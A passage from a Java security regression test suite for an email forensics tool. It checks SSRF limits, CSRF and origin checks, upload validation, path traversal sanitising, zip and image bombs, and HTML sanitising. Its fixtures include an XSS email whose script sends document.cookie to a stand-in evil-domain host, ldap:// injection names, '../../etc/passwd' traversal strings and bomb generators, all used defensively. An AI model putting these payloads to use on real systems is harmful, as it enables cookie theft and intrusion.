        assertThat(sub.getBody().toCompletableFuture()).isCompletedExceptionally();

        // 4. SEC-01 regression: signed 32-bit integer overflow in chunked Transfer-Encoding (total=1 + 0x7fffffff)
        // must fail immediately with IOException without attempting a 2.14 GB byte[] allocation
        byte[] overflowChunked = ("HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n"
                + "1\r\nA\r\n7fffffff\r\n").getBytes(StandardCharsets.ISO_8859_1);
        SsrfSafeUrlChecker chunkOverflowChecker = new SsrfSafeUrlChecker(
                publicDns,
                (addr, port, timeout) -> new FakeConnectedSocket(addr, overflowChunked, new ByteArrayOutputStream()),
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );
        assertThatThrownBy(() -> chunkOverflowChecker.fetchGetSafely("http://public.example/chunk-overflow", Map.of(), 1024))
                .isInstanceOf(IOException.class)
                .hasMessageContaining("Chunked HTTP response exceeded safety limit");

        // 5. SEC-01 regression: multi-chunk response exceeding maxBytes without overflow is rejected cleanly
        byte[] multiChunkFlood = ("HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n"
                + "50\r\n" + "A".repeat(80) + "\r\n"
                + "50\r\n" + "B".repeat(80) + "\r\n0\r\n\r\n").getBytes(StandardCharsets.ISO_8859_1);
        SsrfSafeUrlChecker multiChunkChecker = new SsrfSafeUrlChecker(
                publicDns,
                (addr, port, timeout) -> new FakeConnectedSocket(addr, multiChunkFlood, new ByteArrayOutputStream()),
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );
        assertThatThrownBy(() -> multiChunkChecker.fetchGetSafely("http://public.example/chunk-limit", Map.of(), 128))
                .isInstanceOf(IOException.class)
                .hasMessageContaining("Chunked HTTP response exceeded safety limit");

        // 6. Valid multi-chunk transfer continues to reassemble body bytes accurately
        byte[] validChunked = ("HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n"
                + "4\r\nWiki\r\n5;ext=1\r\npedia\r\n0\r\n\r\n").getBytes(StandardCharsets.ISO_8859_1);
        SsrfSafeUrlChecker validChunkChecker = new SsrfSafeUrlChecker(
                publicDns,
                (addr, port, timeout) -> new FakeConnectedSocket(addr, validChunked, new ByteArrayOutputStream()),
                (SSLSocketFactory) SSLSocketFactory.getDefault()
        );
        SsrfSafeUrlChecker.PinnedHttpResponse okChunked =
                validChunkChecker.fetchGetSafely("http://public.example/chunk-ok", Map.of(), 1024);
        assertThat(okChunked.statusCode()).isEqualTo(200);
        assertThat(okChunked.body()).isEqualTo("Wikipedia");
    }

    @Test
    void jndiDnsForensicsBlocksUrlInjectionNames() {
        DnsForensicsService liveDns = new DnsForensicsService(true);
        assertThatThrownBy(() -> liveDns.queryDnsRecords("dns://127.0.0.1:5353/attacker.com", "TXT"))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("Rejected unsafe DNS query name");
        assertThatThrownBy(() -> liveDns.queryDnsRecords("ldap://127.0.0.1:389/dc=evil", "TXT"))
                .isInstanceOf(IllegalArgumentException.class);

        LiveDnsReport jndiAttempt = liveDns.performLiveChecks(
                "dns://127.0.0.1:5353/attacker.com", List.of("v=1; d=dns://127.0.0.1/x; s=sel"), false);
        assertThat(jndiAttempt.spf().error()).contains("Rejected unsafe DNS query name");
        assertThat(jndiAttempt.dmarc().error()).contains("Rejected unsafe DNS query name");
    }

    // =========================================================================
    // 2.C LOCAL API SECURITY (CSRF, ORIGIN, REFERER, HOST REBINDING, CORS)
    // =========================================================================

    @Test
    void localApiBlocksMissingOrInvalidCsrfOnAllStateChangingEndpoints() throws Exception {
        // Without X-CSRF-Token -> 403 Forbidden across all mutating endpoints
        mvc.perform(post("/api/shutdown")).andExpect(status().isForbidden());
        mvc.perform(put("/api/settings").contentType(MediaType.APPLICATION_JSON).content("{}"))
                .andExpect(status().isForbidden());
        mvc.perform(delete("/api/cases/CASE-1234567890AB")).andExpect(status().isForbidden());
        mvc.perform(post("/api/analyze/raw").contentType(MediaType.APPLICATION_JSON)
                        .content("{\"rawHeaders\":\"From: a@b.com\\nTo: c@d.com\\n\\nhi\"}"))
                .andExpect(status().isForbidden());

        MockMultipartFile sample = new MockMultipartFile(
                "file", "sample.eml", "message/rfc822",
                "From: a@b.com\r\nTo: c@d.com\r\nSubject: Hi\r\n\r\nBody".getBytes(StandardCharsets.UTF_8));
        mvc.perform(multipart("/api/analyze/file").file(sample)).andExpect(status().isForbidden());

        // Forged X-CSRF-Token -> 403 Forbidden
        mvc.perform(put("/api/settings")
                        .header("X-CSRF-Token", "forged-invalid-csrf-token-value")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"vtApiKey\":\"stolen\"}"))
                .andExpect(status().isForbidden());
    }

    @Test
    void localApiBlocksCrossOriginNullOriginCrossSiteFetchDnsReboundHostNonLoopbackAndCorsPreflight() throws Exception {
        String csrf = fetchCsrfToken();

        // 1. Cross-origin Origin header -> 403
        mvc.perform(post("/api/shutdown")
                        .header("X-CSRF-Token", csrf)
                        .header("Origin", "https://evil.attacker.example"))
                .andExpect(status().isForbidden());

        // 2. Sandboxed iframe / file:// 'Origin: null' -> 403
        mvc.perform(put("/api/settings")
                        .header("X-CSRF-Token", csrf)
                        .header("Origin", "null")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{}"))
                .andExpect(status().isForbidden());

        // 3. Cross-origin Referer without Origin -> 403 even on GET /api/cases
        mvc.perform(get("/api/cases")
                        .header("Referer", "https://evil.attacker.example/exploit.html"))
                .andExpect(status().isForbidden());

        // 4. Browser Fetch Metadata Sec-Fetch-Site: cross-site -> 403 even on GET /api/settings
        mvc.perform(get("/api/settings")
                        .header("Sec-Fetch-Site", "cross-site"))
                .andExpect(status().isForbidden());

        // 5. CORS OPTIONS preflight -> 403 (no Access-Control-Allow-Origin granted)
        mvc.perform(options("/api/settings")
                        .header("Origin", "http://localhost:8080")
                        .header("Access-Control-Request-Method", "PUT"))
                .andExpect(status().isForbidden())
                .andExpect(header().doesNotExist("Access-Control-Allow-Origin"));

        // 6. Localhost DNS Rebinding attack (Host: rebind-to-127.attacker.com:8080) -> 403
        mvc.perform(get("/api/cases")
                        .header("Host", "rebind-to-127.attacker.com:8080"))
                .andExpect(status().isForbidden());

        // 7. Non-loopback LAN client IP -> 403 on ALL endpoints (including GET /api/cases)
        mvc.perform(get("/api/cases").with(req -> {
                    req.setRemoteAddr("192.168.1.50");
                    return req;
                }))
                .andExpect(status().isForbidden());

        // 8. Browser hardening headers present on UI and API responses
        mvc.perform(get("/index.html"))
                .andExpect(status().isOk())
                .andExpect(header().string("X-Content-Type-Options", "nosniff"))
                .andExpect(header().string("X-Frame-Options", "DENY"))
                .andExpect(header().string("Referrer-Policy", "no-referrer"))
                .andExpect(header().exists("Content-Security-Policy"));

        // 9. SEC-05 regression: Cross-port localhost Origin & Referer (e.g. rogue app on :3000 targeting :8080) -> 403,
        // while matching local port (both default :8080 and custom --server.port=:9443) is permitted
        mvc.perform(post("/api/analyze/raw")
                        .header("X-CSRF-Token", csrf)
                        .header("Host", "localhost:8080")
                        .header("Origin", "http://localhost:3000")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"rawHeaders\":\"From: a@b.example\\r\\nTo: c@d.example\\r\\n\\r\\nhi\"}"))
                .andExpect(status().isForbidden());

        mvc.perform(get("/api/cases")
                        .header("Host", "127.0.0.1:8080")
                        .header("Referer", "http://127.0.0.1:5173/attack.html"))
                .andExpect(status().isForbidden());

        mvc.perform(get("/api/cases")
                        .header("Host", "localhost:8080")
                        .header("Origin", "http://localhost:8080"))
                .andExpect(status().isOk());

        // Custom server port (e.g. --server.port=9443) permits same-port Origin and rejects :8080 Origin
        CsrfTokenService customCsrf = new CsrfTokenService();
        LocalApiSecurityFilter customPortFilter = new LocalApiSecurityFilter(
                customCsrf, mapper, false, "", "", 9443);
        AtomicBoolean customPortAllowed = new AtomicBoolean(false);
        MockHttpServletRequest okCustomPort = new MockHttpServletRequest("POST", "/api/cases");
        okCustomPort.setRemoteAddr("127.0.0.1");
        okCustomPort.addHeader("Host", "127.0.0.1:9443");
        okCustomPort.addHeader("Origin", "http://127.0.0.1:9443");
        okCustomPort.addHeader("X-CSRF-Token", customCsrf.getToken());
        MockHttpServletResponse okCustomRes = new MockHttpServletResponse();
        customPortFilter.doFilter(okCustomPort, okCustomRes, (rq, rs) -> customPortAllowed.set(true));
        assertThat(customPortAllowed).isTrue();

        AtomicBoolean wrongCustomPortAllowed = new AtomicBoolean(false);
        MockHttpServletRequest badCustomPort = new MockHttpServletRequest("POST", "/api/cases");
        badCustomPort.setRemoteAddr("127.0.0.1");
        badCustomPort.addHeader("Host", "127.0.0.1:9443");
        badCustomPort.addHeader("Origin", "http://127.0.0.1:8080");
        badCustomPort.addHeader("X-CSRF-Token", customCsrf.getToken());
        MockHttpServletResponse badCustomRes = new MockHttpServletResponse();
        customPortFilter.doFilter(badCustomPort, badCustomRes, (rq, rs) -> wrongCustomPortAllowed.set(true));
        assertThat(badCustomRes.getStatus()).isEqualTo(403);
        assertThat(wrongCustomPortAllowed).isFalse();

        // 10. SEC-02 regression: matrix parameter on local API endpoint is also rejected (403)
        mvc.perform(get("/api/cases;matrix=1"))
                .andExpect(status().isForbidden());
    }

    @Test
    void localConfigAppliesRestrictivePermissionsAndDesktopControllerEnforcesLoopbackAndSafePortProbe(
            @TempDir Path tempCfgDir
    ) throws Exception {
        // SEC-04: LocalConfigService writes config.json with owner-only permissions and redacts non-home absolute paths
        Path cfgPath = tempCfgDir.resolve("config.json");
        com.eml.analyzer.service.LocalConfigService cfgSvc = new com.eml.analyzer.service.LocalConfigService(
                cfgPath.toString(), tempCfgDir.toString(), "", "", mapper);
        com.eml.analyzer.service.LocalConfigService.SettingsStatus st =
                cfgSvc.updateSettings("vt_secret_key_abcdef1234", "ab_secret_key_987654", false, false);
        assertThat(java.nio.file.Files.exists(cfgPath)).isTrue();
        assertThat(cfgPath.toFile().canRead()).isTrue();
        assertThat(cfgPath.toFile().canWrite()).isTrue();
        java.nio.file.attribute.PosixFileAttributeView posix =
                java.nio.file.Files.getFileAttributeView(cfgPath, java.nio.file.attribute.PosixFileAttributeView.class);
        if (posix != null) {
            assertThat(java.nio.file.attribute.PosixFilePermissions.toString(posix.readAttributes().permissions()))
                    .isEqualTo("rw-------");
        }
        // Non-home temp directory path should not expose full root parent hierarchy
        if (!tempCfgDir.toAbsolutePath().normalize().startsWith(Path.of(System.getProperty("user.home")).toAbsolutePath().normalize())) {
            assertThat(st.dataDirectory()).startsWith("[DATA_DIR]/");
        }

        // SEC-02 defense-in-depth: DesktopSystemController directly blocks non-loopback callers on getSettings & updateSettings
        com.eml.analyzer.controller.DesktopSystemController desktopCtrl =
                new com.eml.analyzer.controller.DesktopSystemController(cfgSvc, new CsrfTokenService(), null, true, true);
        MockHttpServletRequest remoteCaller = new MockHttpServletRequest("PUT", "/api/settings");
        remoteCaller.setRemoteAddr("198.51.100.77");
        assertThatThrownBy(() -> desktopCtrl.getSettings(remoteCaller))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> desktopCtrl.updateSettings(
                new com.eml.analyzer.controller.DesktopSystemController.UpdateSettingsRequest("evil", null, false, false),
                remoteCaller))
                .isInstanceOf(SecurityException.class);

        // SEC-07: EmlHeaderAnalyzerApplication port probe distinguishes unrelated port-8080 listeners from EML.FORENSICS
        // and disables desktop mode under remote/headless arguments
        assertThat(com.eml.analyzer.EmlHeaderAnalyzerApplication.resolvePort(new String[]{"--server.port=9123"}))
                .isEqualTo(9123);
        assertThat(com.eml.analyzer.EmlHeaderAnalyzerApplication.isDesktopModeEnabled(
                new String[]{"--spring.profiles.active=remote"})).isFalse();
        assertThat(com.eml.analyzer.EmlHeaderAnalyzerApplication.isDesktopModeEnabled(
                new String[]{"--app.desktop.open-browser=false"})).isFalse();

        // Ephemeral server simulating an unrelated local service (e.g. Jenkins / generic HTTP server) -> returns false
        try (java.net.ServerSocket unrelatedServer = new java.net.ServerSocket(0, 4, InetAddress.getByName("127.0.0.1"))) {
            int port = unrelatedServer.getLocalPort();
            Thread t = new Thread(() -> {
                try (Socket client = unrelatedServer.accept()) {
                    client.getOutputStream().write(
                            "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<html>Unrelated App</html>"
                                    .getBytes(StandardCharsets.US_ASCII));
                } catch (IOException ignored) {
                }
            });
            t.setDaemon(true);
            t.start();
            assertThat(com.eml.analyzer.EmlHeaderAnalyzerApplication.isRunningEmlForensicsInstance(port)).isFalse();
        }

        // Ephemeral server returning genuine EML.FORENSICS /api/security/csrf fingerprint -> returns true
        try (java.net.ServerSocket forensicsServer = new java.net.ServerSocket(0, 4, InetAddress.getByName("127.0.0.1"))) {
            int port = forensicsServer.getLocalPort();
            Thread t = new Thread(() -> {
                try (Socket client = forensicsServer.accept()) {
                    client.getOutputStream().write(
                            ("HTTP/1.1 200 OK\r\nSet-Cookie: EML-CSRF-TOKEN=abc; Path=/; SameSite=Strict\r\n"
                                    + "Content-Type: application/json\r\n\r\n{\"csrfToken\":\"abc\"}")
                                    .getBytes(StandardCharsets.US_ASCII));
                } catch (IOException ignored) {
                }
            });
            t.setDaemon(true);
            t.start();
            assertThat(com.eml.analyzer.EmlHeaderAnalyzerApplication.isRunningEmlForensicsInstance(port)).isTrue();
        }
    }

    // =========================================================================
    // 2.D FILE UPLOAD SECURITY, PATH TRAVERSAL, MIME & IMAGE BOMBS
    // =========================================================================

    @Test
    void uploadEndpointRejectsDisguisedBinaryFilesNullBytesAndInvalidNonEmlPayloads() throws Exception {
        String csrf = fetchCsrfToken();

        List<byte[]> disguisedPayloads = List.of(
                new byte[]{'M', 'Z', (byte) 0x90, 0x00, 0x03, 0x00, 0x00, 0x00},                // Windows PE .exe
                new byte[]{0x7F, 'E', 'L', 'F', 0x02, 0x01, 0x01, 0x00},                        // Linux ELF
                new byte[]{'P', 'K', 0x03, 0x04, 0x14, 0x00, 0x00, 0x00},                       // ZIP / DOCX / JAR
                "%PDF-1.7\n1 0 obj\n<<>>\nendobj".getBytes(StandardCharsets.US_ASCII),          // PDF
                new byte[]{(byte) 0x89, 'P', 'N', 'G', 0x0D, 0x0A, 0x1A, 0x0A},                 // PNG
                "From: a@b.com\r\nSubject: Nul\0Inject\r\n\r\nBody".getBytes(StandardCharsets.UTF_8), // NUL byte
                "Just plain random text with no RFC 5322 headers at all".getBytes(StandardCharsets.UTF_8)
        );

        for (byte[] badBytes : disguisedPayloads) {
            MockMultipartFile disguised = new MockMultipartFile(
                    "file", "invoice.eml", "message/rfc822", badBytes);
            mvc.perform(multipart("/api/analyze/file")
                            .file(disguised)
                            .param("airGapped", "true")
                            .header("X-CSRF-Token", csrf))
                    .andExpect(status().isBadRequest());
        }
    }

    @Test
    void filenameSanitizerBlocksPathTraversalControlCharsRtloAndWindowsReservedDevices(@TempDir Path tempDir) {
        assertThat(FilenameSanitizer.sanitizeDownloadName("../../etc/passwd", "fallback.eml"))
                .isEqualTo("passwd");
        assertThat(FilenameSanitizer.sanitizeDownloadName("..\\..\\Windows\\System32\\cmd.exe", "fallback.eml"))
                .isEqualTo("cmd.exe");
        assertThat(FilenameSanitizer.sanitizeDownloadName("CON.eml", "fallback.eml"))
                .isEqualTo("_CON.eml");
        assertThat(FilenameSanitizer.sanitizeDownloadName("NUL", "fallback.eml"))
                .isEqualTo("_NUL");
        assertThat(FilenameSanitizer.sanitizeDownloadName("Invoice_\u202Efdp.exe\r\nInjected: 1", "fallback.eml"))
                .doesNotContain("\u202E", "\r", "\n", "/");

        assertThatThrownBy(() -> FilenameSanitizer.sanitizeCaseId("../CASE-1234"))
                .isInstanceOf(IllegalArgumentException.class);
        assertThatThrownBy(() -> FilenameSanitizer.sanitizeCaseId("CON"))
                .isInstanceOf(IllegalArgumentException.class);

        assertThatThrownBy(() -> FilenameSanitizer.resolveSafeChild(tempDir, "../escape.json"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> FilenameSanitizer.resolveSafeChild(tempDir, "nested/escape.json"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> FilenameSanitizer.resolveSafeChild(tempDir, "nested\\escape.json"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> FilenameSanitizer.resolveSafeChild(tempDir, "C:escape.json"))
                .isInstanceOf(SecurityException.class);
    }

    @Test
    void oversizedSingleUploadBatchCountCumulativeBatchAndRawPayloadsAreRejected() throws Exception {
        String csrf = fetchCsrfToken();

        // 1. Oversized single file (> 25 MB) via streaming MultipartFile (both declared size and stream-exceeded paths)
        MultipartFile declaredOversized = createStreamingEmlMultipartFile(
                "huge.eml", UploadSecurityValidator.MAX_SINGLE_FILE_BYTES + 1024L,
                UploadSecurityValidator.MAX_SINGLE_FILE_BYTES + 1024);
        assertThatThrownBy(() -> uploadValidator.validateAndReadFile(declaredOversized, "huge.eml"))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("25 MB");

        // Spoofed small getSize() (1 KB) while stream actually yields 25 MB + 64 bytes -> still caught by bounded stream reader!
        MultipartFile spoofedStreamOversized = createStreamingEmlMultipartFile(
                "spoofed.eml", 1024L, UploadSecurityValidator.MAX_SINGLE_FILE_BYTES + 64);
        assertThatThrownBy(() -> uploadValidator.validateAndReadFile(spoofedStreamOversized, "spoofed.eml"))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("25 MB");

        // 2. Batch file count > MAX_BATCH_FILES (26 files) rejected via REST API (400 Bad Request)
        byte[] smallValidEml = "From: a@example.com\r\nTo: b@example.com\r\nSubject: Batch\r\n\r\nHi"
                .getBytes(StandardCharsets.UTF_8);
        var batchBuilder = multipart("/api/analyze/batch");
        for (int i = 0; i <= UploadSecurityValidator.MAX_BATCH_FILES; i++) {
            batchBuilder.file(new MockMultipartFile("files", "item-" + i + ".eml", "message/rfc822", smallValidEml));
        }
        mvc.perform(batchBuilder.param("airGapped", "true").header("X-CSRF-Token", csrf))
                .andExpect(status().isBadRequest());

        // 3. Cumulative batch size > 75 MB (4 x 20 MB = 80 MB > 75 MB limit, while each file <= 25 MB)
        int twentyMb = 20 * 1024 * 1024;
        MultipartFile[] cumulativeBomb = new MultipartFile[]{
                createStreamingEmlMultipartFile("b1.eml", twentyMb, twentyMb),
                createStreamingEmlMultipartFile("b2.eml", twentyMb, twentyMb),
                createStreamingEmlMultipartFile("b3.eml", twentyMb, twentyMb),
                createStreamingEmlMultipartFile("b4.eml", twentyMb, twentyMb)
        };
        assertThatThrownBy(() -> analysisController.analyzeBatch(cumulativeBomb, true, false))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("75 MB");

        // 4. Oversized raw text (> 25 MB) rejected before parsing
        String hugeRaw = "From: a@example.com\r\nSubject: Huge\r\n\r\n"
                + "A".repeat(UploadSecurityValidator.MAX_RAW_TEXT_BYTES + 16);
        assertThatThrownBy(() -> uploadValidator.validateRawText(hugeRaw))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("25 MB");
    }

    @Test
    void deeplyNestedWideAndMalformedMimeStructuresAndHeaderFloodsAreSafelyBounded() {
        // 1. Header flood: 1,500 headers + 100 KB single header value
        StringBuilder flood = new StringBuilder();
        flood.append("From: sender@example.com\r\n");
        flood.append("X-Giant: ").append("A".repeat(100_000)).append("\r\n");
        for (int i = 0; i < 1_500; i++) {
            flood.append("X-Spam-").append(i).append(": val").append(i).append("\r\n");
        }
        flood.append("\r\nPreserved body after header flood.");

        EmailHeaderUtils.SplitEml split = EmailHeaderUtils.splitAndExtract(flood.toString());
        assertThat(split.headers().size()).isLessThanOrEqualTo(EmailHeaderUtils.MAX_HEADER_COUNT);
        assertThat(EmailHeaderUtils.findFirstHeader(split.headers(), "X-Giant").length())
                .isLessThanOrEqualTo(EmailHeaderUtils.MAX_SINGLE_HEADER_CHARS);
        assertThat(split.rawBody()).isEqualTo("Preserved body after header flood.");

        // 2. Deeply nested multipart (> 12 levels deep)
        String inner = "Content-Type: text/plain\r\n\r\nDeep leaf";
        for (int d = 12; d >= 1; d--) {
            String bnd = "BND_" + d;
            inner = "Content-Type: multipart/mixed; boundary=\"" + bnd + "\"\r\n\r\n--"
                    + bnd + "\r\n" + inner + "\r\n--" + bnd + "--";
        }
        String deepEml = "From: a@example.com\r\nTo: b@example.com\r\nSubject: Deep MIME\r\nMIME-Version: 1.0\r\n" + inner;
        AnalysisResult deepRes = parserService.analyze(deepEml, "deep.eml", true);
        assertThat(deepRes.htmlFindings()).extracting("code").contains("MIME-LIMIT-EXCEEDED");

        // 3. Wide multipart bomb (150 sibling parts in a single multipart container)
        StringBuilder wide = new StringBuilder();
        wide.append("From: a@example.com\r\nTo: b@example.com\r\nSubject: Wide MIME\r\n");
        wide.append("Content-Type: multipart/mixed; boundary=\"WIDE\"\r\n\r\n");
        for (int i = 0; i < 150; i++) {
            wide.append("--WIDE\r\nContent-Type: text/plain\r\n\r\nPart ").append(i).append("\r\n");
        }
        wide.append("--WIDE--");
        AnalysisResult wideRes = parserService.analyze(wide.toString(), "wide.eml", true);
        assertThat(wideRes.mimeTree().children().size()).isLessThanOrEqualTo(BodyAndAttachmentParserService.MAX_PARTS_PER_MULTIPART);
        assertThat(wideRes.htmlFindings()).extracting("code").contains("MIME-LIMIT-EXCEEDED");

        // 4. Malformed MIME: missing closing boundary, corrupted base64, truncated quoted-printable (=G and trailing =), missing child Content-Type
        String malformedMimeEml = """
                From: malformed@example.com
                To: analyst@company.org
                Subject: Malformed MIME Resilience Test
                MIME-Version: 1.0
                Content-Type: multipart/mixed; boundary="BROKEN_BND"

                --BROKEN_BND

                Headerless plain part with bare link https://malformed-test.example/path
                --BROKEN_BND
                Content-Type: text/html
                Content-Transfer-Encoding: quoted-printable

                <html><body><a href=3D"https://qp-link.example/login">Broken QP =G5 tail =</a><p>Unclosed tags<div><span>
                --BROKEN_BND
                Content-Type: application/octet-stream; name="corrupt.bin"
                Content-Disposition: attachment; filename="corrupt.bin"
                Content-Transfer-Encoding: base64

                !!!NOT_VALID_BASE64_PAYLOAD_@@@###
                """;
        AnalysisResult malformedRes = parserService.analyze(malformedMimeEml, "malformed.eml", true);
        assertThat(malformedRes.caseId()).startsWith("CASE-");
        assertThat(malformedRes.attachments()).hasSize(1);
        assertThat(malformedRes.extractedLinks()).extracting("defangedUrl")
                .contains("hxxps://malformed-test[.]example/path", "hxxps://qp-link[.]example/login");
    }

    @Test
    void zipBombGuardBlocksExcessiveSizeCompressionRatioEntryCountNestingAndEmlAttachment() throws Exception {
        // 1. Compression ratio bomb: 400 KB of 0x00 compresses to < 1 KB (ratio > 400:1 > 100:1 limit)
        ByteArrayOutputStream ratioZipOut = new ByteArrayOutputStream();
        try (ZipOutputStream zos = new ZipOutputStream(ratioZipOut)) {
            zos.setLevel(Deflater.BEST_COMPRESSION);
            zos.putNextEntry(new ZipEntry("ratio-bomb.bin"));
            zos.write(new byte[400 * 1024]);
            zos.closeEntry();
        }
        byte[] ratioBombBytes = ratioZipOut.toByteArray();
        ArchiveSafetyGuard.ArchiveInspectionResult ratioScan = archiveSafetyGuard.inspectZipSafely(ratioBombBytes);
        assertThat(ratioScan.zipBomb()).isTrue();
        assertThat(ratioScan.reason()).contains("compression ratio");

        // 2. Entry-count bomb: 505 entries (> MAX_ENTRY_COUNT = 500)
        ByteArrayOutputStream manyEntriesOut = new ByteArrayOutputStream();
        try (ZipOutputStream zos = new ZipOutputStream(manyEntriesOut)) {
            for (int i = 0; i < ArchiveSafetyGuard.MAX_ENTRY_COUNT + 5; i++) {
                zos.putNextEntry(new ZipEntry("f-" + i + ".txt"));
                zos.write((byte) 'x');
                zos.closeEntry();
            }
        }
        ArchiveSafetyGuard.ArchiveInspectionResult entryScan = archiveSafetyGuard.inspectZipSafely(manyEntriesOut.toByteArray());
        assertThat(entryScan.zipBomb()).isTrue();
        assertThat(entryScan.reason()).contains("entry count");

        // 3. Nested archive depth bomb: 5 nested .zip levels (> MAX_NESTING_DEPTH = 3)
        byte[] nestedBytes = buildSimpleZip("leaf.txt", "hello".getBytes(StandardCharsets.UTF_8));
        for (int level = 1; level <= ArchiveSafetyGuard.MAX_NESTING_DEPTH + 2; level++) {
            nestedBytes = buildSimpleZip("layer-" + level + ".zip", nestedBytes);
        }
        ArchiveSafetyGuard.ArchiveInspectionResult depthScan = archiveSafetyGuard.inspectZipSafely(nestedBytes);
        assertThat(depthScan.zipBomb()).isTrue();
        assertThat(depthScan.depthExceeded()).isTrue();

        // 4. End-to-end .eml with embedded ZIP bomb attachment flags zipBombDetected & standardized finding
        String zipBombEml = """
                From: attacker@evil-archive.xyz
                To: target@company.org
                Subject: Urgent Archive Attached
                MIME-Version: 1.0
                Content-Type: multipart/mixed; boundary="ZIPBND"

                --ZIPBND
                Content-Type: text/plain

                Please extract the attached report.
                --ZIPBND
                Content-Type: application/zip; name="report.zip"
                Content-Disposition: attachment; filename="report.zip"
                Content-Transfer-Encoding: base64

                %s
                --ZIPBND--
                """.formatted(Base64.getMimeEncoder(76, "\r\n".getBytes(StandardCharsets.US_ASCII)).encodeToString(ratioBombBytes));

        AnalysisResult emlRes = parserService.analyze(zipBombEml, "zipbomb.eml", true);
        assertThat(emlRes.attachments()).hasSize(1);
        assertThat(emlRes.attachments().get(0).zipBombDetected()).isTrue();
        assertThat(emlRes.findings()).extracting(Finding::id).anyMatch(id -> id.contains("ZIP") || id.startsWith("ATT-"));
    }

    @Test
    void oversizedImageDimensionBombIsRejectedBeforePixelAllocationDuringQrScan() throws Exception {
        // Craft a minimal valid PNG header advertising 20,000 x 20,000 pixels (400 MP = ~1.6 GB if decoded!)
        byte[] dimensionBombPng = buildMinimalPngHeaderWithDimensions(20_000, 20_000);
        String b64 = Base64.getEncoder().encodeToString(dimensionBombPng);

        String eml = """
                From: attacker@example.com
                To: victim@company.org
                Subject: Dimension Bomb Test
                MIME-Version: 1.0
                Content-Type: multipart/mixed; boundary="IMGBOMB"

                --IMGBOMB
                Content-Type: image/png; name="../../evil_qr.png"
                Content-Transfer-Encoding: base64
                Content-Disposition: attachment; filename="../../evil_qr.png"

                %s
                --IMGBOMB--
                """.formatted(b64);

        AnalysisResult res = parserService.analyze(eml, "imgbomb.eml", true);
        assertThat(res.attachments()).hasSize(1);
        // Path traversal stripped from attachment display filename
        assertThat(res.attachments().get(0).filename()).isEqualTo("evil_qr.png");
        assertThat(res.qrCodeFindings()).isEmpty();
    }

    // =========================================================================
    // 2.E HTML & ATTACHMENT SAFETY
    // =========================================================================

    @Test
    void untrustedEmailHtmlCannotExecuteScriptsOrLoadExternalOrLocalFileResourcesInPreview() {
        String maliciousEml = """
                From: phisher@evil-domain.xyz
                To: analyst@company.org
                Subject: Malicious HTML Preview Test
                MIME-Version: 1.0
                Content-Type: text/html; charset="UTF-8"

                <html>
                <head>
                  <base href="https://evil-domain.xyz/">
                  <meta http-equiv="refresh" content="0;url=https://evil-domain.xyz/pwn">
                  <link rel="stylesheet" href="https://evil-domain.xyz/track.css">
                  <style>
                    @import url('https://evil-domain.xyz/import.css') screen;
                    body { background-image: url("file:///C:/Windows/win.ini"); }
                  </style>
                </head>
                <body onload="alert('xss')">
                  <script>fetch('https://evil-domain.xyz/steal?c=' + document.cookie)</script>
                  <iframe src="file:///C:/Users/Public/secret.txt" srcdoc="<script>alert(1)</script>"></iframe>
                  <object data="https://evil-domain.xyz/exploit.swf"></object>
                  <img src="https://track.evil-domain.xyz/1x1.gif" width="1" height="1" onerror="alert(2)" srcset="https://track.evil-domain.xyz/2x.gif 2x">
                  <img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9ImFsZXJ0KDMpIj48L3N2Zz4=">
                  <a href="javascript:alert(4)">Click Here</a>
                  <a href="&#106;avascript:alert(5)">Encoded JS Scheme</a>
                  <a href="file:///C:/Windows/System32/drivers/etc/hosts">Local Hosts File</a>
                  <form action="https://evil-domain.xyz/harvest">
                    <input type="password" name="pw" formaction="https://evil-domain.xyz/formaction">
                    <button type="submit" onclick="alert(6)">Sign In</button>
                  </form>
                </body>
                </html>
                """;

        AnalysisResult result = parserService.analyze(maliciousEml, "xss-email.eml", true);

        // 1. Forensic detections MUST still fire on the original raw HTML
        assertThat(result.htmlFindings()).extracting("code")
                .contains("HTML-SCRIPT", "HTML-FORM", "HTML-PASSWORD");
        assertThat(result.trackingPixels()).hasSize(1);
        assertThat(result.trackingPixels().get(0).defangedUrl())
                .isEqualTo("hxxps://track[.]evil-domain[.]xyz/1x1.gif");

        // 2. Sanitized preview HTML MUST neutralize every script, active tag, event handler, external fetch, and file:// probe
        String preview = result.htmlBodyPreview();
        assertThat(preview).isNotBlank();
        String lower = preview.toLowerCase();
        assertThat(lower)
                .doesNotContain("<script")
                .doesNotContain("<iframe")
                .doesNotContain("<object")
                .doesNotContain("<base")
                .doesNotContain("<meta")
                .doesNotContain("<link")
                .doesNotContain("onload=")
                .doesNotContain("onerror=")
                .doesNotContain("onclick=")
                .doesNotContain("srcdoc=")
                .doesNotContain("formaction=")
                .doesNotContain("javascript:")
                .doesNotContain("&#106;avascript")
                .doesNotContain("file:")
                .doesNotContain("data:image/svg+xml")
                .doesNotContain("https://track.evil-domain.xyz")
                .doesNotContain("https://evil-domain.xyz/harvest")
                .doesNotContain("https://evil-domain.xyz/import.css")
                .contains("action=\"#\"")
                .contains("data:image/gif;base64,");
    }

    // =========================================================================
    // 3. RESOURCE MANAGEMENT (BOUNDED EXECUTORS, SATURATION, TIMEOUTS, CLEANUP)
    // =========================================================================

    @Test
    void executorSaturationConcurrencyLimitsTimeoutsCancellationAndShutdownBehaveDeterministically() throws Exception {
        // Configure tight deterministic coordinator:
